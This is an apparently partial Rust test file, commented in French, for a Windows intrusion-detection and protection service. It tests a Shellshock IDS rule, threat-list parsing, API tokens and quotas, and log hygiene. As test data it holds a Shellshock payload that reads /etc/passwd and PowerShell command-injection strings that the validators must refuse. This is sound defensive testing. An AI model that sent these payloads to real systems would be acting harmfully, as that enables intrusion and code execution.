/// après finissent par apparaître au hasard dans des octets chiffrés. La règle vise une requête vers un serveur HTTP
/// en clair du poste, avec la forme de l'attaque (« } » dans les 10 octets qui suivent « () { »). Règle entière
/// appliquée : en-tête (adresses, ports) et contenu.
#[test]
fn ids_shellshock_sans_faux_positif_sur_des_octets_quelconques() {
    use crate::capture::Paquet;
    use crate::ids::correspond_paquet_test;
    let regle = crate::ids::REGLES_INTEGREES.lines().find(|l| l.contains("sid:9000011")).expect("règle Shellshock");
    let paquet = |source: [u8; 4], port_source: u16, port_destination: u16, charge: &'static [u8]| Paquet {
        entrant: true, proto: 6, source: source.into(), destination: [192, 168, 0, 10].into(), port_source,
        port_destination, longueur: 40 + charge.len(), drapeaux: 0x18, charge,
    };
    let attaque: &[u8] = b"GET /cgi-bin/x HTTP/1.1\r\nUser-Agent: () { :; }; /bin/cat /etc/passwd\r\n\r\n";
    // Positif : requête Shellshock vers le port 80 du poste, depuis Internet
    assert_eq!(correspond_paquet_test(regle, &paquet([203, 0, 113, 5], 50000, 80, attaque)), Some(true), "attaque vers le port 80");
    assert_eq!(correspond_paquet_test(regle, &paquet([203, 0, 113, 5], 50000, 8080, b"Referer: () { _; } >_[$($())] { echo x; }\r\n")),
        Some(true), "variante vers le port 8080");
    // Négatifs : octets chiffrés ou quelconques (« () { » puis « }; » loin après), réponse d'un port 443, port TLS
    let mut quelconque = vec![0x17u8, 0x03, 0x03, 0x40, 0x00];
    quelconque.extend_from_slice(b"() {");
    quelconque.extend(std::iter::repeat(0xA5u8).take(500));
    quelconque.extend_from_slice(b"};");
    let quelconque: &'static [u8] = Box::leak(quelconque.into_boxed_slice());
    assert_eq!(correspond_paquet_test(regle, &paquet([203, 0, 113, 5], 50000, 80, quelconque)), Some(false), "« }} » loin de « () {{ »");
    assert_eq!(correspond_paquet_test(regle, &paquet([203, 0, 113, 5], 443, 50001, attaque)), Some(false), "réponse d'un serveur (port 443)");
    assert_eq!(correspond_paquet_test(regle, &paquet([203, 0, 113, 5], 50000, 443, attaque)), Some(false), "port TLS du poste");
    assert_eq!(correspond_paquet_test(regle, &paquet([192, 168, 0, 20], 50000, 80, attaque)), Some(false), "source du réseau local");
}

// ------------------------------------------------------------ adresses

#[test]
fn reseaux_reserves() {
    let ip = |s: &str| u32::from(s.parse::<Ipv4Addr>().unwrap());
    assert!(crate::menaces::recouvre_reserve_test(ip("172.0.0.0"), ip("172.255.255.255")), "172.0.0.0/8 contient 172.16.0.0/12");
    assert!(crate::menaces::recouvre_reserve_test(ip("100.0.0.0"), ip("100.255.255.255")), "CGNAT");
    assert!(!crate::menaces::recouvre_reserve_test(ip("8.8.8.0"), ip("8.8.8.255")));
}

/// Préfixe IPv6 hors bornes dans une liste de menaces téléchargée : « /129 » faisait lire ip[16] dans dans_reseau6
/// (panique, service arrêté par panic = "abort", et de nouveau à chaque redémarrage tant que la liste est en cache).
/// Une entrée invalide est écartée ; les préfixes de /16 à /128 restent pris en compte.
#[test]
fn liste_de_menaces_prefixe_ipv6_hors_bornes() {
    use crate::menaces::ajouter_et_chercher_test as essai;
    let cible = "2001:4860:4860::8888";
    for l in [129, 130, 255, 999, 4294967295u32] {
        let (n, trouve) = essai(&[&format!("2001:4860::/{l}")], cible);
        assert_eq!((n, trouve), (0, None), "/{l} : entrée refusée, aucune panique");
        // Le cas qui plantait : adresse cherchée identique au préfixe (les 16 octets comparés, puis ip[16])
        assert_eq!(essai(&[&format!("{cible}/{l}")], cible), (0, None), "{cible}/{l}");
    }
    for l in [0, 8, 15] {
        assert_eq!(essai(&[&format!("2001::/{l}")], cible).0, 0, "/{l} : trop large, refusé");
    }
    assert_eq!(essai(&["2001:4860::/16"], cible), (1, Some("essai".into())));
    assert_eq!(essai(&["2001:4860:4860::/48"], cible), (1, Some("essai".into())));
    assert_eq!(essai(&["2001:4860:4860::8888/127"], cible), (1, Some("essai".into())));
    assert_eq!(essai(&["2001:4860:4860::8888/128"], cible), (1, Some("essai".into())));
    assert_eq!(essai(&["2001:4860:4860::8889/128"], cible), (1, None));
    // Une ligne invalide parmi d'autres n'empêche pas les suivantes
    assert_eq!(essai(&["2001:db8::/200", "2001:4860::/32"], cible), (1, Some("essai".into())));
}

#[test]
fn plages_du_mode_panique() {
    let epargnee: Ipv4Addr = "1.1.1.1".parse().unwrap();
    let plages = crate::reponse::plages_internet(&[epargnee]);
    let dans = |ip: Ipv4Addr| plages.iter().any(|p| {
        let (a, b) = p.split_once('-').unwrap();
        let (a, b): (Ipv4Addr, Ipv4Addr) = (a.parse().unwrap(), b.parse().unwrap());
        u32::from(ip) >= u32::from(a) && u32::from(ip) <= u32::from(b)
    });
    assert!(dans("8.8.8.8".parse().unwrap()));
    assert!(!dans(epargnee), "serveur épargné");
    for local in ["192.168.1.254", "10.0.0.1", "172.16.5.5", "100.64.0.1", "224.0.0.252"] {
        assert!(!dans(local.parse().unwrap()), "{local} ne doit pas être bloqué");
    }
}

/// Lot 5 : jeton de l'API en échec fermé (BCryptGenRandom en échec ou octets nuls : aucun jeton, donc pas d'API),
/// et /api/v1/sante, servie sans jeton, ne dit plus le nom de la machine
#[test]
fn lot5_api_jeton_echec_ferme_et_sante_anonyme() {
    use crate::api::{corps_sante, jeton_depuis_alea};
    assert_eq!(jeton_depuis_alea(false, &[7u8; 32]), None, "générateur en échec : pas de jeton");
    assert_eq!(jeton_depuis_alea(true, &[0u8; 32]), None, "octets nuls : pas de jeton");
    assert_eq!(jeton_depuis_alea(true, &[0u8; 8]), None, "trop court : pas de jeton");
    let j = jeton_depuis_alea(true, &[0xab; 32]).unwrap();
    assert_eq!(j, "ab".repeat(32));
    let s = corps_sante();
    assert!(s.contains(r#""Ok":true"#) && s.contains(crate::commun::VERSION), "{s}");
    assert!(!s.contains("Hote"), "nom de la machine renvoyé sans jeton : {s}");
    let hote = crate::export::hote_local();
    assert!(hote.is_empty() || !s.contains(&hote), "nom de la machine renvoyé sans jeton : {s}");
    // Revue : un jeton DÉJÀ présent n'est repris que s'il a la forme d'un jeton créé par le service
    use crate::api::jeton_valide;
    assert!(jeton_valide(&"ab".repeat(32)));
    assert!(jeton_valide(&"0123456789ABCDEF".repeat(4)), "majuscules hexadécimales acceptées");
    assert!(!jeton_valide(&"0".repeat(64)), "jeton nul refusé");
    assert!(!jeton_valide(&"a".repeat(32)), "32 caractères : trop court");
    assert!(!jeton_valide(&"a".repeat(65)), "trop long");
    assert!(!jeton_valide(&"g".repeat(64)), "non hexadécimal");
    assert!(!jeton_valide(""), "vide");
}

#[test]
fn api_adresses_autorisees() {
    let l = vec!["192.168.1.10".to_string(), "10.0.0.0/8".to_string()];
    assert!(crate::api::autorisee_test("192.168.1.10".parse().unwrap(), &l));
    assert!(crate::api::autorisee_test("10.20.30.40".parse().unwrap(), &l));
    assert!(!crate::api::autorisee_test("192.168.1.11".parse().unwrap(), &l));
    assert!(crate::api::autorisee_test("127.0.0.1".parse().unwrap(), &[]));
    assert_eq!(crate::api::decoder_test("a%20b+c%3A%"), "a b c:%");
}

/// T-18 : états effectifs de l'export syslog et de l'API publiés dans etat.json (`Syslog`, `Api`) : réglage coupé
/// « Desactive » ; UDP jamais « Joignable » (un datagramme émis n'est pas confirmé) ; rien d'envoyé depuis le démarrage ou
/// le dernier réglage, ou écoute en cours d'ouverture : « NonVerifiable » ; échec : « EnEchec ». Ni hôte ni port publiés
#[test]
fn t18_etats_syslog_et_api() {
    use crate::export::{etat_syslog, DernierEnvoi};
    for d in [DernierEnvoi::Aucun, DernierEnvoi::TcpRemis, DernierEnvoi::UdpEmis, DernierEnvoi::Echec] {
        assert_eq!(etat_syslog(false, d), "Desactive", "{d:?}");
    }
    assert_eq!(etat_syslog(true, DernierEnvoi::TcpRemis), "Joignable");
    assert_eq!(etat_syslog(true, DernierEnvoi::UdpEmis), "NonVerifiable");
    assert_eq!(etat_syslog(true, DernierEnvoi::Aucun), "NonVerifiable");
    assert_eq!(etat_syslog(true, DernierEnvoi::Echec), "EnEchec");
    use crate::api::{etat_api, EtatEcoute};
    for e in [EtatEcoute::EnCours, EtatEcoute::Ouverte, EtatEcoute::Echec] {
        assert_eq!(etat_api(false, e), "Desactive", "{e:?}");
    }
    assert_eq!(etat_api(true, EtatEcoute::Ouverte), "Joignable");
    assert_eq!(etat_api(true, EtatEcoute::Echec), "EnEchec");
    assert_eq!(etat_api(true, EtatEcoute::EnCours), "NonVerifiable");
    assert_eq!(crate::api::etat_publie(false), crate::commun::EtatSortie { actif: false, etat: "Desactive".into() });
    assert_eq!(serde_json::to_string(&crate::commun::EtatSortie { actif: true, etat: "EnEchec".into() }).unwrap(), r#"{"Actif":true,"Etat":"EnEchec"}"#);
    // Câblage : ce que le fil d'envoi et le fil d'écoute savent déjà
    let x = include_str!("export.rs").replace("\r\n", "\n");
    let b = &x[x.find("fn boucle(").unwrap()..];
    let b = &b[..b.find("\n}\n").unwrap()];
    assert!(b.contains("config = c;\n                // Nouveaux réglages : rien n'est encore su de la nouvelle destination\n                noter_envoi(DernierEnvoi::Aucun);"));
    assert!(b.contains("noter_envoi(if config.protocole.eq_ignore_ascii_case(\"TCP\") { DernierEnvoi::TcpRemis } else { DernierEnvoi::UdpEmis });"));
    assert!(b.contains("Err(e) => {\n                        noter_envoi(DernierEnvoi::Echec);"));
    assert!(x.contains("if config.protocole.eq_ignore_ascii_case(\"TCP\") {"), "même critère que l'envoi");
    let a = include_str!("api.rs").replace("\r\n", "\n");
    let d = &a[a.find("pub fn demarrer(config: &ConfigApi)").unwrap()..];
    let d = &d[..d.find("\n}\n").unwrap()];
    assert!(d.contains("jeton impossible à créer avec ses droits\");\n        noter_ecoute(generation, EtatEcoute::Echec);"));
    assert!(d.contains("impossible d'écouter sur {adresse}\"));\n            noter_ecoute(generation, EtatEcoute::Echec);"));
    assert!(d.contains("écoute sur {adresse}\"));\n        noter_ecoute(generation, EtatEcoute::Ouverte);"));
    assert!(d.find("noter_ecoute(generation, EtatEcoute::EnCours);").unwrap() < d.find("if !config.actif").unwrap(), "nouvelle génération : écoute pas encore sue");
    // Audit de #308, S308-02 : écoute terminée alors que sa génération est la courante, « EnEchec » ; arrêt normal par
    // une génération suivante, rien n'est noté
    let apres = &d[d.find("ecouter(&ecoute, &jeton").expect("ecouter")..];
    assert!(apres.contains("noter_ecoute(generation, EtatEcoute::Echec);"), "Joignable redescendu à la fin de l'écoute");
    use crate::api::ecoute_notable;
    assert!(ecoute_notable(3, 3, 3), "fil sorti, génération courante : noté");
    assert!(!ecoute_notable(3, 3, 4), "génération suivante : rien noté");
    assert!(!ecoute_notable(3, 4, 4), "jamais par-dessus une génération plus récente");
    assert!(ecoute_notable(4, 3, 4));
}

/// Audit SEC-009 (AUD3-01) et SEC-007 (AUD3-04) : seule la partie avant « / » était vérifiée, la suite allait telle
/// quelle dans un script PowerShell exécuté en SYSTEM ; un réseau IPv6 ouvrait le pare-feu sans être jamais reconnu
#[test]
fn audit_api_adresses_autorisees_strictes() {
    use crate::api::{adresse_autorisee_valide as valide, adresses_invalides, liste_powershell};
    for a in ["10.0.0.1", "192.168.1.0/24", "10.0.0.0/8", "203.0.113.7/32"] {
        assert!(valide(a), "{a}");
    }
    for a in ["10.0.0.1/$(New-Item C:\\x)", "10.0.0.1/x|Out-Null", "10.0.0.1/8;calc", "10.0.0.1/24`n", "fd00::/64", "2001:db8::1",
              "10.0.0.1/7", "10.0.0.1/33", "10.0.0.1/0", "10.0.0.1/", "10.0.0.1/+24", "10.0.0.1/024", "exemple.test"] {
        assert!(!valide(a), "{a} : refusé");
    }
    assert_eq!(adresses_invalides("10.0.0.1, 10.0.0.1/x|Out-Null ; fd00::/64"), vec!["10.0.0.1/x|Out-Null", "fd00::/64"]);
    assert!(adresses_invalides("10.0.0.1;192.168.1.0/24").is_empty());
    // Script : chaînes entre apostrophes, jamais de texte libre ; liste vide : rien n'est ouvert
    assert_eq!(liste_powershell(&["10.0.0.1".into(), "192.168.1.0/24".into()]), "@('10.0.0.1','192.168.1.0/24')");
    assert_eq!(liste_powershell(&["10.0.0.1/$(x)".into()]), "'127.0.0.1'");
    assert_eq!(liste_powershell(&[]), "'127.0.0.1'");
}

/// Audit du 2026-11-23, A-1-3 : décision pure des places de l'API. Saturation simulée : 16 connexions muettes de la boucle
/// locale, API ouverte sur le réseau : 4 places seulement, puis le SIEM distant est toujours servi, jusqu'à 16 places en
/// tout. Écoute locale seule : aucun quota ne départage les clients (limite déclarée). Signal : une fois par fenêtre
#[test]
fn audit_a13_api_places_boucle_locale_et_signal() {
    use crate::api::{admettre, connexion_du_poste, message_refus, Admission, Places, SignalRefus, FENETRE_SIGNAL_REFUS, MAX_CONNEXIONS, MAX_LOCALES};
    use std::time::{Duration, Instant};
    // S295-02 : connexion du poste = boucle locale, ou adresse distante égale à l'adresse locale de la connexion (le poste
    // vers sa propre adresse réseau, dans un réseau de SIEM autorisé) ; adresse locale illisible : du poste
    let ip = |t: &str| t.parse::<std::net::IpAddr>().unwrap();
    assert!(connexion_du_poste(ip("127.0.0.1"), Some(ip("127.0.0.1"))));
    assert!(connexion_du_poste(ip("127.0.0.5"), Some(ip("127.0.0.1"))), "toute la boucle locale");
    assert!(connexion_du_poste(ip("::1"), Some(ip("::1"))));
    assert!(connexion_du_poste(ip("192.168.1.20"), Some(ip("192.168.1.20"))), "le poste vers sa propre adresse réseau");
    assert!(!connexion_du_poste(ip("192.168.1.30"), Some(ip("192.168.1.20"))), "SIEM du même réseau : distant");
    assert!(connexion_du_poste(ip("192.168.1.30"), None), "adresse locale illisible : quota le plus strict");
    let prendre = |p: &mut Places, locale: bool, reseau: bool| {
        let a = admettre(*p, locale, true, reseau);
        if a == Admission::Acceptee {
            p.total += 1;
            p.locales += usize::from(locale);
        }
        a
    };
    let mut p = Places::default();
    let locales: Vec<Admission> = (0..16).map(|_| prendre(&mut p, true, true)).collect();
    assert_eq!(locales.iter().filter(|a| **a == Admission::Acceptee).count(), MAX_LOCALES, "{locales:?}");
    assert!(locales[MAX_LOCALES..].iter().all(|a| *a == Admission::QuotaLocal), "{locales:?}");
    assert_eq!(p, Places { total: MAX_LOCALES, locales: MAX_LOCALES });
    for i in 0..MAX_CONNEXIONS - MAX_LOCALES {
        assert_eq!(prendre(&mut p, false, true), Admission::Acceptee, "SIEM distant servi malgré la boucle locale ({i})");
    }
    assert_eq!(prendre(&mut p, false, true), Admission::Plein, "16 places en tout");
    assert_eq!(admettre(Places::default(), false, false, true), Admission::AdresseRefusee, "adresse hors liste");
    // Écoute locale seule : tous les clients viennent de la boucle locale, 16 places
    let mut l = Places::default();
    assert!((0..MAX_CONNEXIONS).all(|_| prendre(&mut l, true, false) == Admission::Acceptee));
    assert_eq!(prendre(&mut l, true, false), Admission::Plein);
    // Signal : premier refus aussitôt, puis rien dans la fenêtre, puis les refus comptés depuis, après la fenêtre
    let t0 = Instant::now();
    let mut s = SignalRefus::default();
    assert_eq!(s.noter(Admission::Acceptee, t0), None);
    assert_eq!(s.noter(Admission::AdresseRefusee, t0), None, "adresse hors liste : pas de signal (pare-feu)");
    assert_eq!(s.noter(Admission::QuotaLocal, t0), Some((1, 0)));
    for k in 1..=11 {
        assert_eq!(s.noter(if k % 2 == 0 { Admission::Plein } else { Admission::QuotaLocal }, t0 + Duration::from_secs(k)), None, "une ligne par fenêtre");
    }
    assert_eq!(s.noter(Admission::QuotaLocal, t0 + FENETRE_SIGNAL_REFUS + Duration::from_secs(1)), Some((7, 5)));
    assert_eq!((s.quota_local, s.plein), (0, 0), "compte remis à zéro");
    let m = message_refus(7, 5);
    assert!(m.contains("7 venue(s) du poste") && m.contains("5 avec les 16 places") && m.contains("A-1-3"), "{m}");
}

/// A-1-3, sur de vraies connexions : 16 connexions muettes de la boucle locale, API ouverte sur le réseau : 4 gardées,
/// 12 fermées aussitôt, un seul signal ; places rendues quand les clients partent, puis /api/v1/sante servie. Écoute
/// locale seule : 16 gardées, la 17e fermée (limite déclarée : aucun quota ne départage des clients tous locaux)
#[test]
fn audit_a13_api_saturation_boucle_locale() {
    use crate::api::{ecouter, Places, SignalRefus, MAX_CONNEXIONS, MAX_LOCALES};
    use std::io::{ErrorKind, Read, Write};
    use std::net::{TcpListener, TcpStream};
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::Mutex;
    use std::time::{Duration, Instant};
    static PLACES_RESEAU: Mutex<Places> = Mutex::new(Places { total: 0, locales: 0 });
    static PLACES_LOCAL: Mutex<Places> = Mutex::new(Places { total: 0, locales: 0 });
    static SIGNAL_RESEAU: Mutex<SignalRefus> = Mutex::new(SignalRefus { dernier: None, quota_local: 0, plein: 0 });
    static SIGNAL_LOCAL: Mutex<SignalRefus> = Mutex::new(SignalRefus { dernier: None, quota_local: 0, plein: 0 });
    static FIN: AtomicBool = AtomicBool::new(false);
    let lancer = |reseau: bool, places: &'static Mutex<Places>, signal: &'static Mutex<SignalRefus>| {
        let ecoute = TcpListener::bind("127.0.0.1:0").unwrap();
        ecoute.set_nonblocking(true).unwrap();
        let adresse = ecoute.local_addr().unwrap();
        let fil = std::thread::spawn(move || ecouter(&ecoute, &"ab".repeat(32), &["192.0.2.10".to_string()], reseau, places, signal, &|| !FIN.load(Ordering::SeqCst)));
        (adresse, fil)
    };
    // Fermée par le serveur : fin de flux ou connexion coupée ; gardée : rien à lire avant l'échéance du client (courte :
    // le serveur ferme lui-même une connexion muette après 5 s, tout doit être lu avant)
    let fermee = |c: &mut TcpStream| {
        c.set_read_timeout(Some(Duration::from_millis(100))).unwrap();
        match c.read(&mut [0u8; 16]) {
            Ok(0) => true,
            Ok(_) => false,
            Err(e) => !matches!(e.kind(), ErrorKind::WouldBlock | ErrorKind::TimedOut),
        }
    };
    let attendre = |places: &Mutex<Places>, voulu: Places| {
        let debut = Instant::now();
        while *places.lock().unwrap() != voulu && debut.elapsed() < Duration::from_secs(5) {
            std::thread::sleep(Duration::from_millis(50));
        }
        *places.lock().unwrap()
    };

    // API ouverte sur le réseau
    let (adresse, fil_reseau) = lancer(true, &PLACES_RESEAU, &SIGNAL_RESEAU);
    let mut muettes: Vec<TcpStream> = (0..16).map(|_| TcpStream::connect(adresse).unwrap()).collect();
    assert_eq!(attendre(&PLACES_RESEAU, Places { total: MAX_LOCALES, locales: MAX_LOCALES }), Places { total: MAX_LOCALES, locales: MAX_LOCALES });
    std::thread::sleep(Duration::from_millis(600));
    let fermees = muettes.iter_mut().map(fermee).filter(|f| *f).count();
    assert_eq!(fermees, 16 - MAX_LOCALES, "boucle locale au-delà de ses places : fermée aussitôt");
    {
        let s = SIGNAL_RESEAU.lock().unwrap();
        assert!(s.dernier.is_some(), "refus signalé");
        assert_eq!((s.quota_local, s.plein), (16 - MAX_LOCALES as u64 - 1, 0), "un seul signal, les refus suivants comptés");
    }
    drop(muettes);
    assert_eq!(attendre(&PLACES_RESEAU, Places::default()), Places::default(), "places rendues");
    let mut c = TcpStream::connect(adresse).unwrap();
    c.write_all(b"GET /api/v1/sante HTTP/1.1\r\nHost: x\r\n\r\n").unwrap();
    c.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
    let mut r = String::new();
    let _ = c.read_to_string(&mut r);
    assert!(r.starts_with("HTTP/1.1 200") && r.contains("deR4Tizer"), "{r}");

    // Écoute locale seule
    let (adresse, fil_local) = lancer(false, &PLACES_LOCAL, &SIGNAL_LOCAL);
    let mut muettes: Vec<TcpStream> = (0..=MAX_CONNEXIONS).map(|_| TcpStream::connect(adresse).unwrap()).collect();
    assert_eq!(attendre(&PLACES_LOCAL, Places { total: MAX_CONNEXIONS, locales: MAX_CONNEXIONS }).total, MAX_CONNEXIONS);
    std::thread::sleep(Duration::from_millis(600));
    assert_eq!(muettes.iter_mut().map(fermee).filter(|f| *f).count(), 1, "17e fermée");
    assert!(SIGNAL_LOCAL.lock().unwrap().dernier.is_some(), "refus signalé");
    FIN.store(true, Ordering::SeqCst);
    drop(muettes);
    fil_reseau.join().unwrap();
    fil_local.join().unwrap();
}

/// Décision pure de la partie « vraie connexion » de S295-02 : Ok(true) la faire, Ok(false) la sauter (hors CI : demande
/// du pare-feu sur un poste de travail), Err en CI sans adresse réseau (un saut silencieux y rendrait « ok » sans preuve)
fn partie_reseau_s295_02(en_ci: bool, adresse: bool) -> Result<bool, &'static str> {
    match (en_ci, adresse) {
        (false, _) => Ok(false),
        (true, true) => Ok(true),
        (true, false) => Err("audit_s295_02 : en CI, le poste n'a pas d'adresse réseau ; la vraie connexion ne peut pas être faite"),
    }
}

/// Suivi de #297 : en CI (GITHUB_ACTIONS), la partie « vraie connexion » de S295-02 échoue si elle ne peut pas se faire
#[test]
fn audit_s295_02_en_ci_sans_adresse_echoue() {
    assert_eq!(partie_reseau_s295_02(false, false), Ok(false));
    assert_eq!(partie_reseau_s295_02(false, true), Ok(false), "hors CI : toujours sautée");
    assert_eq!(partie_reseau_s295_02(true, true), Ok(true));
    assert!(partie_reseau_s295_02(true, false).is_err(), "en CI sans adresse : échec, pas un saut");
}

/// S295-02 (prérelecture de #295) : `ecouter` classe bien ses connexions par `connexion_du_poste`, et non plus par la
/// seule boucle locale. Structure : la classification de `ecouter` passe par `connexion_du_poste(pair.ip(),
/// flux.local_addr())`. Vraie connexion : le poste vers sa propre adresse réseau (non bouclée), API ouverte sur le
/// réseau et cette adresse autorisée : 16 connexions muettes, 4 gardées, 12 fermées. Seulement en CI (GITHUB_ACTIONS) :
/// écouter sur une adresse réseau fait afficher par le pare-feu de Windows une demande d'autorisation sur un poste de
/// travail, à laquelle le test ne doit pas exposer l'utilisateur ; hors CI, cette partie est sautée et le dit (la partie
/// de structure s'exécute toujours). En CI, sans adresse réseau, le test échoue au lieu de réussir sans rien prouver
/// (suivi de #297, `partie_reseau_s295_02`)
#[test]
fn audit_s295_02_ecouter_compte_le_poste_par_son_adresse() {
    use crate::api::{ecouter, Places, SignalRefus, MAX_LOCALES};
    use std::io::{ErrorKind, Read};
    use std::net::{TcpListener, TcpStream, UdpSocket};
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::Mutex;
    use std::time::{Duration, Instant};
    let api = include_str!("api.rs").replace("\r\n", "\n");
    let e = &api[api.find("pub fn ecouter(").unwrap()..];
    let e = &e[..e.find("\n}\n").unwrap()];
    assert!(e.contains("let locale = connexion_du_poste(pair.ip(), flux.local_addr().ok().map(|a| a.ip()));"), "classification par connexion_du_poste");
    assert!(!e.contains("is_loopback()"), "plus de classification par la seule boucle locale");

    let en_ci = std::env::var_os("GITHUB_ACTIONS").is_some();
    if !en_ci {
        eprintln!("audit_s295_02 : vraie connexion sautée hors CI (demande du pare-feu sur un poste de travail)");
        return;
    }
    // Adresse réseau du poste : celle que choisirait une connexion sortante (aucun paquet envoyé par connect en UDP)
    let adresse = UdpSocket::bind("0.0.0.0:0").and_then(|u| { u.connect("192.0.2.1:9")?; u.local_addr() }).map(|a| a.ip());
    let adresse = adresse.ok().filter(|i| !i.is_loopback() && !i.is_unspecified());
    let ip = match (partie_reseau_s295_02(en_ci, adresse.is_some()), adresse) {
        (Ok(true), Some(ip)) => ip,
        (Ok(_), _) => return,
        (Err(m), _) => panic!("{m}"),
    };
    static PLACES: Mutex<Places> = Mutex::new(Places { total: 0, locales: 0 });
    static SIGNAL: Mutex<SignalRefus> = Mutex::new(SignalRefus { dernier: None, quota_local: 0, plein: 0 });
    static FIN: AtomicBool = AtomicBool::new(false);
    let ecoute = TcpListener::bind((ip, 0)).unwrap();
    ecoute.set_nonblocking(true).unwrap();
    let cible = ecoute.local_addr().unwrap();
    let autorisees = vec![ip.to_string()];
    let fil = std::thread::spawn(move || ecouter(&ecoute, &"ab".repeat(32), &autorisees, true, &PLACES, &SIGNAL, &|| !FIN.load(Ordering::SeqCst)));
    let mut muettes: Vec<TcpStream> = (0..16).map(|_| TcpStream::connect(cible).unwrap()).collect();
    let debut = Instant::now();
    while *PLACES.lock().unwrap() != (Places { total: MAX_LOCALES, locales: MAX_LOCALES }) && debut.elapsed() < Duration::from_secs(5) {
        std::thread::sleep(Duration::from_millis(50));
    }
    std::thread::sleep(Duration::from_millis(600));
    assert_eq!(*PLACES.lock().unwrap(), Places { total: MAX_LOCALES, locales: MAX_LOCALES }, "connexions du poste par {ip} : comptées du poste");
    let fermees = muettes.iter_mut().map(|c| {
        c.set_read_timeout(Some(Duration::from_millis(100))).unwrap();
        match c.read(&mut [0u8; 16]) {
            Ok(0) => true,
            Ok(_) => false,
            Err(e) => !matches!(e.kind(), ErrorKind::WouldBlock | ErrorKind::TimedOut),
        }
    }).filter(|f| *f).count();
    assert_eq!(fermees, 16 - MAX_LOCALES, "le poste par sa propre adresse : au-delà de ses places, fermé aussitôt");
    FIN.store(true, Ordering::SeqCst);
    drop(muettes);
    fil.join().unwrap();
}

#[test]
fn reglages_de_l_interface_avec_blocs_nuls() {
    // Ce qu'envoie l'interface tant que config.json n'existe pas (première installation) : blocs non créés,
    // sérialisés à null. Refusé, le passage en anglais échouait en « réglages illisibles »
    let json = r#"{"Langue":"en","Syslog":{"Actif":false,"Hote":"","Port":514,"Protocole":"UDP","Format":"JSON","NiveauMin":"Alerte"},"Api":{"Actif":false,"Port":8642,"Reseau":false,"Adresses":null},"Ips":false,"ListesRestreintes":false,"Notifications":null,"Maj":null,"BlocageAutoMenaces":true,"ReponseAutoRancongiciel":true}"#;
    let c: crate::commun::Config = serde_json::from_str(json).expect("réglages de l'interface lisibles");
    assert_eq!(c.langue, "en");
    assert_eq!(c.api.adresses, "");
    let defaut = crate::commun::Config::default();
    assert_eq!(c.maj.url, defaut.maj.url, "bloc nul : valeurs par défaut");
    assert_eq!(c.notifications.niveau_min, defaut.notifications.niveau_min);
}

// ------------------------------------------------------------ mise en forme

#[test]
fn horodatage_et_base64() {
    let t = std::time::UNIX_EPOCH + std::time::Duration::from_secs(1_792_998_000);
    assert_eq!(crate::export::horodatage_utc(t), "2026-10-26T07:00:00.000Z");
    assert_eq!(crate::notifications::base64_test(b"Ma"), "TWE=");
    assert_eq!(crate::notifications::base64_test("é".as_bytes()), "w6k=");
}

/// Audit AUD2-02 : powershell.exe n'est pas dans System32 même, un nom nu était cherché dans le PATH par SYSTEM.
/// Chemin absolu, et aucun module du service ne lance plus « powershell.exe » par son seul nom.
#[test]
fn audit_powershell_par_chemin_absolu() {
    let p = crate::natif::powershell_exe();
    assert!(std::path::Path::new(&p).is_absolute() && p.to_lowercase().ends_with(r"\system32\windowspowershell\v1.0\powershell.exe"), "{p}");
    assert!(std::path::Path::new(&p).is_file(), "{p} introuvable");
    let nus = [concat!("Command::new(", "\"powershell.exe\")"), concat!("Command::new(", "\"powershell\")")];
    for (nom, source) in [("api", include_str!("api.rs")), ("baseline", include_str!("baseline.rs")), ("blocage", include_str!("blocage.rs")),
                          ("capture", include_str!("capture.rs")), ("maj", include_str!("maj.rs")), ("parefeu", include_str!("parefeu.rs")),
                          ("protection", include_str!("protection.rs")), ("reponse", include_str!("reponse.rs")), ("moniteur", include_str!("moniteur.rs")),
                          ("hygiene", include_str!("hygiene.rs")), ("natif", include_str!("natif.rs")), ("gpo", include_str!("gpo.rs"))] {
        assert!(!nus.iter().any(|nu| source.contains(nu)), "{nom}.rs lance encore powershell.exe par son seul nom");
    }
    // msiexec du script de mise à jour (SYSTEM) : par son chemin absolu, jamais cherché dans le PATH
    assert!(!include_str!("maj.rs").contains(concat!("Start-Process ", "msiexec")), "msiexec cherché dans le PATH");
    // curl : -q en premier argument partout (aucun .curlrc lu ; -q n'agit qu'en premier)
    let appel = concat!("Command::new(", "crate::natif::curl_exe())");
    for (nom, source) in [("menaces", include_str!("menaces.rs")), ("maj", include_str!("maj.rs")), ("notifications", include_str!("notifications.rs")),
                          ("dpi", include_str!("dpi.rs")), ("geoip", include_str!("geoip.rs")), ("hygiene", include_str!("hygiene.rs"))] {
        for (i, _) in source.match_indices(appel) {
            let suite: String = source[i + appel.len()..].chars().filter(|c| !c.is_whitespace()).take(20).collect();
            assert!(suite.starts_with(".args([\"-q\"") || suite.starts_with(".arg(\"-q\")"), "{nom}.rs : curl sans -q en premier ({suite})");
        }
    }
}

/// Audit AUD4-05 : un nom DNS, NBNS ou UPnP, une ligne de commande contenant une fin de ligne ajoutaient de fausses
/// lignes horodatées au journal du service
#[test]
fn audit_journal_une_seule_ligne_par_message() {
    let l = crate::commun::ligne_de_journal("nom a\r\n2026-10-25 10:00:00  faux\u{2028}suite\u{0}\tfin");
    assert!(!l.chars().any(|c| c.is_control() || c == '\u{2028}' || c == '\u{2029}'), "{l:?}");
    assert!(l.contains("2026-10-25 10:00:00  faux") && l.starts_with("nom a"));
    assert_eq!(crate::commun::ligne_de_journal("é ordinaire"), "é ordinaire");
}

/// Audit du 2026-11-23, A-8-3 : rotation du journal sur 5 générations (journal.1 à journal.5) ; la plus ancienne seule
/// est remplacée ; une ligne dit l'intervalle couvert par la génération qui vient de tourner
#[test]
fn journal_rotation_cinq_generations() {
    use crate::commun::{rotation_due, tourner_journal, GENERATIONS_JOURNAL, TAILLE_JOURNAL};
    assert_eq!(GENERATIONS_JOURNAL, 5);
    assert!(!rotation_due(TAILLE_JOURNAL) && rotation_due(TAILLE_JOURNAL + 1) && !rotation_due(0));
    let d = dossier_test("journal-rotation");
    let journal = d.join("journal.txt");
    for n in 1..=7 {
        std::fs::write(&journal, format!("2026-11-{n:02} 08:00:00  premier {n}\r\n2026-11-{n:02} 18:30:00  dernier {n}\r\n")).unwrap();
        let ligne = tourner_journal(&d).expect("rotation faite");
        assert!(ligne.contains(&format!("2026-11-{n:02} 08:00:00")) && ligne.contains(&format!("2026-11-{n:02} 18:30:00")) && ligne.contains("journal.1.txt"), "{ligne}");
        assert!(!journal.exists(), "journal.txt repart à vide");
    }
